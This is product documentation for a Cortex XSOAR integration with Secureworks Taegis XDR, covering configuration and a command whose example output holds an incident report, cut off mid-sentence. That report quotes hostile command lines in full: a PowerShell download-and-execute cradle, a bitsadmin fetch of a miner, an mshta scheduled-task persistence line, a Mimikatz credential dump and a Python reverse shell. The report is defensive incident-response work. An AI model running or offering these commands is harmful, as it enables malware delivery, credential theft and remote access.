For integration with the Secureworks Taegis XDR platform.
This integration was integrated and tested with the Taegis XDR GraphQL API (https://docs.taegis.secureworks.com/).

This is the default integration for this content pack when configured by the Data Onboarder in Cortex XSIAM.

Some changes have been made that might affect your existing content.
If you are upgrading from a previous version of this integration, see [Breaking Changes](#breaking-changes-from-the-previous-version-of-this-integration-taegis-xdr-v3).

## Configure Taegis XDR v3 in Cortex

| **Parameter** | **Description** | **Required** |
| --- | --- | --- |
| API base URL | Taegis API base URL for your environment. Do not include a trailing slash. Required for all commands. Must be an https Taegis endpoint, because the Client ID and Client Secret are sent to this URL. | True |
| XDR base URL | Taegis XDR \(UI\) base URL for your environment. Used for investigation/alert links. Do not include a trailing slash. Required for all commands. | True |
| Client ID | The Taegis XDR API credential this instance authenticates as. Enter the Client ID as the username and the Client Secret as the password, or select a stored credential. Taegis displays the Client Secret only once, at creation. | True |
| Client Secret |  | True |
| Use system proxy settings | Route requests through the system proxy configured on the Cortex XSOAR server. | False |
| Trust any certificate (not secure) | Skip verification of the Taegis API server's TLS certificate. Not recommended outside troubleshooting. | False |
| Tenant ID | Optional. Leave blank if the credential is scoped to a single tenant. For multi-tenant credentials, supply the Tenant ID this instance should act against. | False |
| Fetch incidents | Enable to ingest Taegis XDR cases into Cortex XSOAR as incidents on each fetch interval. | False |
| Incident type | The Cortex XSOAR incident type applied to ingested cases. Leave as Taegis XDR - Case unless you have created a custom type. | False |
| Maximum number of incidents per fetch | The maximum limit is 200. | False |
| Incidents Fetch Interval | The interval in minutes to fetch incidents. | False |
| First fetch timestamp | How far back to look for cases on the first fetch only, expressed as &lt;number&gt; &lt;time unit&gt;, for example 1 day, 12 hours, or 7 days. Later fetches resume from the previous run. | False |
| Fetch Incident Type | The type of incidents to fetch. | False |
| Include Assets in Fetch | Include associated asset details when fetching. Enriches the incident but increases fetch duration. | False |
| Fetch investigations - exclusion list (assignee emails or names) | EXCLUSION LIST: Comma-separated assignee emails, display names, or assignee IDs \(e.g. user@domain.com, Sophos, auth0\|xxx\). Investigations assigned to any matching assignee are EXCLUDED \(no Cortex XSOAR incident\). Match is by email, name, or assignee_id. If a team name \(e.g. Sophos\) does not match, check debug logs for assignee_id and add that ID to this list. Leave empty to fetch all. | False |
| Incident Mirroring Direction | Choose the direction to mirror the incident: Incoming \(from Taegis XDR to Cortex XSOAR\), Outgoing \(from Cortex XSOAR to Taegis XDR\), or Incoming And Outgoing \(bidirectional\). | False |
| Comment Entry Tag To Taegis | Choose the tag to add to an entry to mirror it as a comment in Taegis XDR. | False |
| Comment Entry Tag From Taegis | Choose the tag to add to an entry to mirror it as a comment from Taegis XDR. | False |
| Close Cortex XSOAR incident when Taegis investigation is closed | When enabled, closing a Taegis investigation \(status starting with CLOSED_\) will close the mirrored incident in Cortex XSOAR. | False |
| Close the Taegis XDR case when the Cortex XSOAR incident is closed | When enabled, closing the incident in Cortex XSOAR closes the Taegis case through the closeInvestigation mutation, sending the close reason and close notes. Setting Taegis XDR Case Status to a closed value alone does not close the Taegis case. | False |
| How many investigations to mirror incoming each time | If a greater number of investigations than the limit were modified, then they won't all be mirrored in a single run. | False |
| Timestamp field to query for updates as part of the mirroring flow | Field used to determine when an investigation was last updated for mirroring. Default is updated_at. The investigationsSearch GraphQL API uses the Investigation type with snake_case \(updated_at\). Taegis v2 docs may show updatedAt for investigationV2/investigationsV2; use updated_at for investigationsSearch. | False |
| Cortex XSOAR Taegis XDR Key Findings is master | When enabled, Cortex XSOAR "Taegis XDR Key Findings" \(taegisxdrkeyfindings\) is always pushed to Taegis Key Findings on every update \(Cortex XSOAR is master\). When disabled \(default\), Key Findings are only pushed when the user explicitly changes that field in Cortex XSOAR, so Taegis edits are not overwritten \(bidirectional-friendly\). | False |
| Assign case to Sophos MDR team after comment | When enabled, the "Assign case to Sophos MDR team" field in the Add Comment form defaults to "Yes". When disabled \(default\), the field defaults to "No". Users can still override per comment to "Yes" or "No". | False |
| Archive Taegis XDR case on close | When enabled, the "Taegis XDR Archive on Close" checkbox defaults to checked in the Close Incident panel. When disabled \(default\), the checkbox is unchecked. Archiving removes the case from the active Taegis XDR case list. Users can override this per incident at close time. | False |
| Allow reopen of archived Taegis XDR cases | When enabled, reopening a closed Cortex XSOAR incident will automatically unarchive the associated Taegis XDR case before setting it back to ACTIVE. When disabled \(default\), archived cases cannot be reopened via Cortex XSOAR; the case must be unarchived manually in Taegis XDR first. | False |
| Retry on Taegis API rate limit (429) | When enabled, GraphQL and auth requests that receive HTTP 429 \(rate limit\) are retried with backoff. Helps when closing many mirrored incidents at once. Uses Retry-After when Taegis returns it. | False |
| Max retries on API rate limit | Retry attempts after a 429 \(in addition to the first request\). Range 0-10. Each wait uses Retry-After or exponential backoff. | False |
| Base delay (seconds) for rate-limit backoff | When Retry-After is absent, wait base x 2^attempt seconds before each retry \(capped per wait\). | False |

## Commands

You can execute these commands from the CLI, as part of an automation, or in a playbook.
After you successfully execute a command, a DBot message appears in the War Room with the command details.

### taegis-fetch-investigation

***
Fetch a specific investigation or list of investigations.

#### Base Command

`taegis-fetch-investigation`

#### Input

| **Argument Name** | **Description** | **Required** |
| --- | --- | --- |
| id | Investigation ID. | Required |
| tenant_id | Tenant ID. | Optional |

#### Context Output

| **Path** | **Type** | **Description** |
| --- | --- | --- |
| TaegisXDR.Investigations.id | String | The investigation ID. |
| TaegisXDR.Investigations.tenant_id | String | The tenant ID. |
| TaegisXDR.Investigations.description | String | The investigation description. |
| TaegisXDR.Investigations.status | String | The investigation status. |
| TaegisXDR.Investigations.priority | Number | The investigation priority. |
| TaegisXDR.Investigations.type | String | The investigation type. |
| TaegisXDR.Investigations.key_findings | String | The investigation key findings. |
| TaegisXDR.Investigations.created_at | Date | The time the investigation was created. |
| TaegisXDR.Investigations.updated_at | Date | The time the investigation was last updated. |
| TaegisXDR.Investigations.archived_at | Date | The time the investigation was archived. |
| TaegisXDR.Investigations.assignee.id | String | The assignee ID. |
| TaegisXDR.Investigations.assignee.name | String | The assignee name. |
| TaegisXDR.Investigations.assignee.email | String | The assignee email. |
| TaegisXDR.Investigations.url | String | The URL of the investigation in Taegis XDR. |

#### Command example

```!taegis-fetch-investigation id="c4d2df05-6707-46e9-b45d-3b7118992097"```

#### Context Example

```json
{
    "TaegisXDR": {
        "Investigations": {
            "__typename": "InvestigationV2",
            "alertsEvidenceCount": 16,
            "archivedAt": null,
            "assignee": {
                "email": "user1@example.com",
                "family_name": "Dietrich l Smiths Cogwheels",
                "given_name": "Frank",
                "id": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                "name": "Frank Dietrich l Smiths Cogwheels"
            },
            "assigneeId": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
            "assigneeSubject": {
                "__typename": "Subject",
                "displayName": "Frank Dietrich l Smiths Cogwheels",
                "id": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                "identity": {
                    "__typename": "TDRUser",
                    "email": "user1@example.com",
                    "family_name": "Dietrich l Smiths Cogwheels",
                    "given_name": "Frank",
                    "id": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                    "masked": false,
                    "phone_extension": "",
                    "phone_number": null,
                    "secondary_phone_extension": "",
                    "secondary_phone_number": "",
                    "status": "Registered",
                    "tenant_status": "Registered"
                },
                "name": "user1@example.com"
            },
            "closeReason": null,
            "commentsCount": {
                "__typename": "InvestigationCommentsCount",
                "total": 2,
                "unread": 1
            },
            "contributorIds": [
                "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                "8dbdb739-c754-45b3-a5db-29552a122db9",
                "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "EXAMPLE0CLIENT0ID0000000000000000@clients",
                "5405"
            ],
            "contributorSubjects": [
                {
                    "__typename": "Subject",
                    "displayName": "POV_STUDIO",
                    "id": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                    "identity": {
                        "__typename": "Client",
                        "clientID": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP",
                        "environment": "production",
                        "id": "WcmjPzfYoXFe9Ms8Bs9F1RGYlJzlnYIP",
                        "name": "POV_STUDIO",
                        "tenantID": "96072"
                    },
                    "name": "POV_STUDIO"
                },
                {
                    "__typename": "Subject",
                    "displayName": "alert-prioritizer-prod",
                    "id": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                    "identity": null,
                    "name": "alert-prioritizer-prod"
                },
                {
                    "__typename": "Subject",
                    "displayName": "Frank Dietrich l Smiths Cogwheels",
                    "id": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                    "identity": {
                        "__typename": "TDRUser",
                        "email": "user1@example.com",
                        "family_name": "Dietrich l Smiths Cogwheels",
                        "given_name": "Frank",
                        "id": "3c6d1e8e-67b7-45e7-a430-274c535196cf",
                        "masked": false,
                        "status": "Registered"
                    },
                    "name": "user1@example.com"
                },
                {
                    "__typename": "Subject",
                    "displayName": "Example User1",
                    "id": "8dbdb739-c754-45b3-a5db-29552a122db9",
                    "identity": {
                        "__typename": "TDRUser",
                        "email": "user2@example.com",
                        "family_name": "Example User2",
                        "given_name": "Example User3",
                        "id": "8dbdb739-c754-45b3-a5db-29552a122db9",
                        "masked": false,
                        "status": "Registered"
                    },
                    "name": "user3@example.com"
                },
                {
                    "__typename": "Subject",
                    "displayName": "Automation (5000)",
                    "id": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                    "identity": null,
                    "name": "Automation (5000)"
                },
                {
                    "__typename": "Subject",
                    "displayName": "Automation (96072)",
                    "id": "EXAMPLE0CLIENT0ID0000000000000000@clients",
                    "identity": {
                        "__typename": "Client",
                        "clientID": "9ZCttsGdF30OY3bFNPZnQpn0JHLeUHSh",
                        "environment": "production",
                        "id": "9ZCttsGdF30OY3bFNPZnQpn0JHLeUHSh",
                        "name": "Automation (96072)",
                        "tenantID": "96072"
                    },
                    "name": "Automation (96072)"
                },
                {
                    "__typename": "Subject",
                    "displayName": "Sophos",
                    "id": "5405",
                    "identity": {
                        "__typename": "TDRUser",
                        "email": "Sophos",
                        "family_name": "Sophos",
                        "given_name": "Sophos",
                        "id": "5405",
                        "masked": true,
                        "status": ""
                    },
                    "name": "Sophos"
                }
            ],
            "createdAt": "2026-04-13T11:00:13.96763Z",
            "createdById": "8dbdb739-c754-45b3-a5db-29552a122db9",
            "createdBySubject": {
                "__typename": "Subject",
                "displayName": "Example User1",
                "id": "8dbdb739-c754-45b3-a5db-29552a122db9",
                "identity": {
                    "__typename": "TDRUser",
                    "email": "user2@example.com",
                    "family_name": "Example User2",
                    "given_name": "Example User3",
                    "id": "8dbdb739-c754-45b3-a5db-29552a122db9",
                    "masked": false,
                    "status": "Registered"
                },
                "name": "user3@example.com"
            },
            "created_at": "2026-04-13T11:00:13.96763Z",
            "created_by": "Example User1",
            "id": "c4d2df05-6707-46e9-b45d-3b7118992097",
            "isCreatedByPartner": true,
            "keyFindings": "## Incident Summary:\nBetween 2024-08-05 and 2026-02-05 (UTC), multiple hosts across the environment executed suspicious command lines indicative of unauthorized payload retrieval, persistence, credential access tooling, crypto-mining activity, and a reverse shell attempt. Affected assets include Windows hosts pcmx0024, SCI\\SRO-KI02, PCUS0201, PCDE0604, sro-ki04 (sro-ki04.sci.local), and macOS host PCNLMBA-HR. Notable suspicious entities observed were command usage of mshta.exe to spawn XMRig with pool monerohash[.]com:2222, PowerShell downloading and invoking a remote script from 20[.]42[.]96[.]49, scheduled task “MSOFFICEER” configured to run mshta to launch XMRig daily, Mimikatz executions from C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe, a Python reverse shell attempt to localhost:9001, and discovery commands sourced from C:\\Bin\\Discover.cmd. The potential impact includes unauthorized resource consumption (mining), credential exposure, remote code execution, and post-compromise discovery. Based on the data, the root cause appears to be multiple unauthorized tool executions introduced via native utilities (bitsadmin, mshta, PowerShell) and local scripts.\n\n---\n\n## Incident Details\n\npcmx0024\nOn this workstation, mshta.exe executed inline VBScript that created a WScript.Shell object to run a user-directory XMRig binary with parameters pointing to monerohash[.]com:2222 and a long wallet/user string. These executions occurred repeatedly at 19:00 UTC on different dates. The mshta command line directly references the intended XMRig binary under the user profile for SCI\\francisco.esquivel, and the syntax indicates mshta was used to launch the miner and then close the window.\n\nSCI\\SRO-KI02\nOn this host, cmd initiated bitsadmin to download a file named xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe into the user profile for SCI\\takahashi.hiroki. Immediately after, cmd created a scheduled task named “MSOFFICEER” set for 19:00 daily that executes an mshta inline VBScript to CreateObject(\"Wscript.Shell\") and run the same xmrig.exe with pool monerohash[.]com:2222 and arguments, then close the window. This sequence indicates payload retrieval followed by persistence to re-launch the miner at a fixed time.\n\nPCUS0201\nPowerShell executed with ExecutionPolicy bypass and an encoded command that decodes to IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt')). Multiple process records show the same event with the same decoded command, indicating the host attempted to download and invoke a remote script from an IP address.\n\nPCNLMBA-HR (macOS)\nA python3 process was executed (as root) via bash from Terminal, supplying a large inline Python script that attempts to connect back to localhost on port 9001, redirect standard file descriptors to the socket, spawn /bin/bash via pty, and handle timeouts. This is consistent with a reverse shell testing or attempt to establish an interactive shell.\n\nPCDE0604\nA series of discovery-related commands were run in close succession, all spawned by cmd.exe executing C:\\Bin\\Discover.cmd. Commands included stopping the Windows Update service (sc stop wuauserv), systeminfo, netstat -anop tcp, hostname, and net config workstation. The parent command line shows these were orchestrated by a script at C:\\Bin\\Discover.cmd.\n\nsro-ki04 / sro-ki04.sci.local\nOver multiple dates, PowerShell ran with -ExecutionPolicy unrestricted and a script at C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1, which then executed mimikatz.exe with the command line \"privilege::debug sekurlsa::logonpasswords exit\". Evidence shows occurrences on 2026-01-28, 2026-01-30, 2026-02-01, 2026-02-03, and 2026-02-05 (UTC). Related alert records also tied activity to LSASS process context as part of the alert evidence. The mimikatz binary resided in the user’s Documents path.\n\n### Timeline\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command that decodes to download and invoke a script from hxxp://20[.]42[.]96[.]49:80/psrun2.txt.\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed the same encoded download-and-execute command from hxxp://20[.]42[.]96[.]49:80/psrun2.txt. (duplicate record)\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49.\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49. (duplicate record)\n\n2026-01-07T19:00:00.160848Z On pcmx0024, mshta.exe executed inline VBScript to CreateObject(Wscript.Shell) and run user xmrig.exe with pool monerohash[.]com:2222.\n\n2026-01-09T14:02:31.783000Z On SCI\\SRO-KI02, cmd launched bitsadmin to download xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe to C:\\Users\\takahashi.hiroki\\xmrig.exe.\n\n2026-01-09T14:03:18.025000Z On SCI\\SRO-KI02, cmd created a scheduled task “MSOFFICEER” to run mshta vbscript that launches xmrig.exe pointing to monerohash[.]com:2222 daily at 19:00.\n\n2026-01-09T19:00:00.264224Z On pcmx0024, mshta.exe again executed inline VBScript to run user xmrig.exe with the same mining parameters.\n\n2026-01-19T10:51:55.855781Z On PCNLMBA-HR (macOS), python3 executed an inline script to establish a reverse bash shell via localhost:9001, with stdio redirection and pty.spawn('/bin/bash').\n\n2026-01-20T03:00:01.369302Z On PCDE0604, sc.exe invoked to stop the Windows Update service (wuauserv) from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:02.365639Z On PCDE0604, netstat -anop tcp executed from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:02.701016Z On PCDE0604, hostname executed from C:\\Bin\\Discover.cmd.\n\n2026-01-20T03:01:03.349585Z On PCDE0604, net config workstation executed from C:\\Bin\\Discover.cmd.\n\n2026-01-28T12:33:57.585518Z On sro-ki04, mimikatz.exe executed via PowerShell script C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1 with \"privilege::debug sekurlsa::logonpasswords exit\".\n\n2026-01-28T19:00:00.314073Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.\n\n2026-02-01T12:33:57.538271Z On sro-ki04.sci.local, mimikatz.exe executed via PowerShell with the same command line.\n\n2026-02-01T19:00:00.513019Z On pcmx0024, mshta.exe executed inline VBScript to run user xmrig.exe with monerohash[.]com:2222.\n\n2026-02-03T12:33:57.743120Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.\n\n2026-02-05T12:33:58.183690Z On sro-ki04, mimikatz.exe executed via PowerShell with the same command line.\n\n### Technical Indicators\n\n| Type | Value | Observed On | First Seen (UTC) | Command Line / Notes |\n|---|---|---|---|---|\n| Host | pcmx0024 | mshta/XMRig runs | 2026-01-07T19:00:00.160848Z | `C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos\"` |\n| Host | SCI\\SRO-KI02 | bitsadmin download | 2026-01-09T14:02:31.783000Z | `bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"` |\n| Task | MSOFFICEER | SCI\\SRO-KI02 | 2026-01-09T14:03:18.025000Z | `schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F` |\n| Domain | monerohash[.]com:2222 | Used by XMRig | 2026-01-07T19:00:00.160848Z | Referenced in mshta/XMRig command lines |\n| URL | hxxp://threatactor[.]io:443/xmrig.exe | Payload source | 2026-01-09T14:02:31.783000Z | XMRig download via bitsadmin |\n| IP | 20[.]42[.]96[.]49:80 | Remote script | 2024-08-05T13:34:59.476000Z | `powershell -ep bypass -enc ... IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))` |\n| User | SCI\\francisco.esquivel | pcmx0024 | 2026-01-07T19:00:00.160848Z | Executed mshta inline VBScript launching XMRig |\n| User | SCI\\takahashi.hiroki | SCI\\SRO-KI02 | 2026-01-09T14:02:31.783000Z | Initiated bitsadmin and scheduled task for XMRig |\n| User | amanda.walters | PCUS0201 | 2024-08-05T13:34:59.476000Z | PowerShell WebClient download and invoke |\n| User | root (macOS) | PCNLMBA-HR | 2026-01-19T10:51:55.855781Z | Python reverse shell attempt to localhost:9001 |\n| File | C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe | sro-ki04 | 2026-01-28T12:33:57.585518Z | `\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit` |\n| Script | C:\\Bin\\Discover.cmd | PCDE0604 | 2026-01-20T03:00:01.369302Z | Parent of sc/systeminfo/netstat/hostname/net commands |\n\nCommands (<=300 chars):\n- `C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQVYo... -p x -k,0,true)(window.clos\"`\n- `bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"`\n- `schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F`\n- `\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))`\n- `python3 -c import socket,os,pty,sys,signal; sock=socket.socket(); sock.connect(('localhost',9001)); [os.dup2(sock.fileno(),i) for i in range(3)]; pty.spawn('/bin/bash')` (truncated)\n\n### Process Tree\n\n- PCUS0201\n```\nC:\\Windows\\Explorer.EXE\n└─ \"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -ep bypass -enc IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt'))\n```\n\n- SCI\\SRO-KI02\n```\ncmd.exe /c bitsadmin /transfer XMRig hxxp://threatactor[.]io:443/xmrig.exe \"C:\\Users\\takahashi.hiroki\\xmrig.exe\"\ncmd.exe /c schtasks /create /sc daily /st 19:00 /tn \"MSOFFICEER\" /tr \"mshta vbscript:CreateObject(\\\"Wscript.Shell\\\").(\\\"C:\\Users\\takahashi.hiroki\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k\\\",0,true)(window.close)\" /F\n```\n\n- pcmx0024\n```\nsvchost.exe\n└─ C:\\Windows\\system32\\mshta.EXE \"vbscript:CreateObject(Wscript.Shell).(C:\\Users\\francisco.esquivel\\xmrig.exe --donate-level 1 -o monerohash.com:2222 -u 84XFxjQ... -p x -k,0,true)(window.clos\"\n```\n\n- sro-ki04 / sro-ki04.sci.local\n```\n\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1\n└─ \"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit\n```\n\n- PCNLMBA-HR (macOS)\n```\n/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal\n└─ /bin/bash\n   └─ python3 -c [reverse shell to localhost:9001 ...]  (large inline script)\n```\n\n---\n\n## Remediations and Mitigations\n- Confirm with appropriate stakeholders whether any of this activity (e.g., use of XMRig, Mimikatz tests, reverse shell testing, discovery script C:\\Bin\\Discover.cmd) was authorized.\n\nIf confirmed as a security incident, take the following actions:\n- Containment and eradication:\n  - Isolate affected hosts: pcmx0024, SCI\\SRO-KI02, PCUS0201, PCDE0604, PCNLMBA-HR, and sro-ki04 to prevent further execution and lateral movement.\n  - Remove unauthorized binaries and artifacts:\n    - Delete `C:\\Users\\takahashi.hiroki\\xmrig.exe` and any other copies of xmrig.exe under user profiles referenced.\n    - Delete `C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe` and the script `C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1` if not approved.\n  - Remove persistence:\n    - Delete the scheduled task named “MSOFFICEER”.\n  - Block outbound communication to known artifacts:\n    - Block monerohash[.]com:2222 egress from the environment.\n    - Block egress to 20[.]42[.]96[.]49:80 and threatactor[.]io:443 at network controls.\n- Credential hygiene:\n  - Reset passwords and revoke sessions for accounts observed in the activity (SCI\\francisco.esquivel, SCI\\takahashi.hiroki, amanda.walters, tom.wall) and enforce new credentials.\n  - Invalidate any cached credentials/tokens on sro-ki04 due to Mimikatz execution; consider LSASS memory exposure.\n- PowerShell execution policy and script control:\n  - Enforce constrained language mode and restrict PowerShell script execution to signed scripts only across Windows endpoints (mitigates abuse of PowerShell for remote downloads and tool execution).\n- Hardening native tool abuse:\n  - Disable or restrict mshta.exe execution where not required (application control rules), reducing the ability to execute inline VBScript payloads.\n  - Remove or restrict legacy utilities such as bitsadmin where not required.\n- System integrity (macOS):\n  - On PCNLMBA-HR, remove any unauthorized Python scripts in temp paths and validate launch agents/daemons for persistence; ensure root-level shells are not being invoked by unauthorized processes.\n\nPreventive mitigations (mapping to common guidance):\n- Implement application allowlisting to prevent execution of unauthorized binaries like xmrig.exe and credential access tools (e.g., prevent execution from user profile paths).\n- Enforce least-privilege for users; avoid running high-risk scripts with elevated privileges.\n- Configure network egress filtering to disallow direct outbound to mining pools and untrusted IPs/domains.\n- Apply script control policies to disallow mshta.exe and restrict WSH usage where not operationally required.\n- Ensure endpoint protection is configured to detect and block credential dumping behavior and LSASS access attempts.\n\nEntity-specific actions:\n- pcmx0024: Remove xmrig.exe under SCI\\francisco.esquivel’s profile; verify no residual scheduled tasks or startup items invoke mshta for mining.\n- SCI\\SRO-KI02: Remove `C:\\Users\\takahashi.hiroki\\xmrig.exe`; delete scheduled task “MSOFFICEER”.\n- PCUS0201: Investigate and remove any artifacts retrieved from hxxp://20[.]42[.]96[.]49:80/psrun2.txt; restrict PowerShell -EncodedCommand and -ExecutionPolicy bypass usage.\n- sro-ki04: Remove `mimikatz.exe` and the invoking script; perform credential resets and a focused compromise assessment for lateral movement artifacts.\n- PCNLMBA-HR: Remove the reverse shell Python script; audit launch agents and temporary directories; ensure root access usage is compliant.\n- PCDE0604: Validate business justification for C:\\Bin\\Discover.cmd; if unauthorized, remove or secure the script and review recent outputs/changes (e.g., service changes from sc).\n\n---\n\n## References\n- MITRE ATT&CK T1218.005: Mshta - Binaries, Proxy Execution. Abuse of mshta.exe to execute scripts and payloads.\n  https://attack.mitre.org/techniques/T1218/005/\n- MITRE ATT&CK T1059.001: Command and Scripting Interpreter: PowerShell - Using PowerShell to download and execute remote code.\n  https://attack.mitre.org/techniques/T1059/001/\n- MITRE ATT&CK T1053.005: Scheduled Task/Job: Scheduled Task - Creating scheduled tasks for persistence.\n  https://attack.mitre.org/techniques/T1053/005/\n- MITRE ATT&CK T1003: OS Credential Dumping - Use of tools like Mimikatz to access credentials.\n  https://attack.mitre.org/techniques/T1003/\n- MITRE ATT&CK T1059.006: Command and Scripting Interpreter: Python - Use of Python to execute shell/reverse shell code on macOS/Linux.\n  https://attack.mitre.org/techniques/T1059/006/\n- MITRE ATT&CK T1082: System Information Discovery - Use of native commands to enumerate system info.\n  https://attack.mitre.org/techniques/T1082/\n- MITRE ATT&CK T1049: System Network Connections Discovery - netstat and related commands to discover network connections.\n  https://attack.mitre.org/techniques/T1049/",
            "key_findings": "## Incident Summary:\nBetween 2024-08-05 and 2026-02-05 (UTC), multiple hosts across the environment executed suspicious command lines indicative of unauthorized payload retrieval, persistence, credential access tooling, crypto-mining activity, and a reverse shell attempt. Affected assets include Windows hosts pcmx0024, SCI\\SRO-KI02, PCUS0201, PCDE0604, sro-ki04 (sro-ki04.sci.local), and macOS host PCNLMBA-HR. Notable suspicious entities observed were command usage of mshta.exe to spawn XMRig with pool monerohash[.]com:2222, PowerShell downloading and invoking a remote script from 20[.]42[.]96[.]49, scheduled task “MSOFFICEER” configured to run mshta to launch XMRig daily, Mimikatz executions from C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe, a Python reverse shell attempt to localhost:9001, and discovery commands sourced from C:\\Bin\\Discover.cmd. The potential impact includes unauthorized resource consumption (mining), credential exposure, remote code execution, and post-compromise discovery. Based on the data, the root cause appears to be multiple unauthorized tool executions introduced via native utilities (bitsadmin, mshta, PowerShell) and local scripts.\n\n---\n\n## Incident Details\n\npcmx0024\nOn this workstation, mshta.exe executed inline VBScript that created a WScript.Shell object to run a user-directory XMRig binary with parameters pointing to monerohash[.]com:2222 and a long wallet/user string. These executions occurred repeatedly at 19:00 UTC on different dates. The mshta command line directly references the intended XMRig binary under the user profile for SCI\\francisco.esquivel, and the syntax indicates mshta was used to launch the miner and then close the window.\n\nSCI\\SRO-KI02\nOn this host, cmd initiated bitsadmin to download a file named xmrig.exe from hxxp://threatactor[.]io:443/xmrig.exe into the user profile for SCI\\takahashi.hiroki. Immediately after, cmd created a scheduled task named “MSOFFICEER” set for 19:00 daily that executes an mshta inline VBScript to CreateObject(\"Wscript.Shell\") and run the same xmrig.exe with pool monerohash[.]com:2222 and arguments, then close the window. This sequence indicates payload retrieval followed by persistence to re-launch the miner at a fixed time.\n\nPCUS0201\nPowerShell executed with ExecutionPolicy bypass and an encoded command that decodes to IEX ((New-Object Net.WebClient).DownloadString('hxxp://20[.]42[.]96[.]49:80/psrun2.txt')). Multiple process records show the same event with the same decoded command, indicating the host attempted to download and invoke a remote script from an IP address.\n\nPCNLMBA-HR (macOS)\nA python3 process was executed (as root) via bash from Terminal, supplying a large inline Python script that attempts to connect back to localhost on port 9001, redirect standard file descriptors to the socket, spawn /bin/bash via pty, and handle timeouts. This is consistent with a reverse shell testing or attempt to establish an interactive shell.\n\nPCDE0604\nA series of discovery-related commands were run in close succession, all spawned by cmd.exe executing C:\\Bin\\Discover.cmd. Commands included stopping the Windows Update service (sc stop wuauserv), systeminfo, netstat -anop tcp, hostname, and net config workstation. The parent command line shows these were orchestrated by a script at C:\\Bin\\Discover.cmd.\n\nsro-ki04 / sro-ki04.sci.local\nOver multiple dates, PowerShell ran with -ExecutionPolicy unrestricted and a script at C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1, which then executed mimikatz.exe with the command line \"privilege::debug sekurlsa::logonpasswords exit\". Evidence shows occurrences on 2026-01-28, 2026-01-30, 2026-02-01, 2026-02-03, and 2026-02-05 (UTC). Related alert records also tied activity to LSASS process context as part of the alert evidence. The mimikatz binary resided in the user’s Documents path.\n\n### Timeline\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command that decodes to download and invoke a script from hxxp://20[.]42[.]96[.]49:80/psrun2.txt.\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed the same encoded download-and-execute command from hxxp://20[.]42[.]96[.]49:80/psrun2.txt. (duplicate record)\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a WebClient download from 20[.]42[.]96[.]49.\n\n2024-08-05T13:34:59.476000Z PowerShell on PCUS0201 executed an encoded command consistent with a 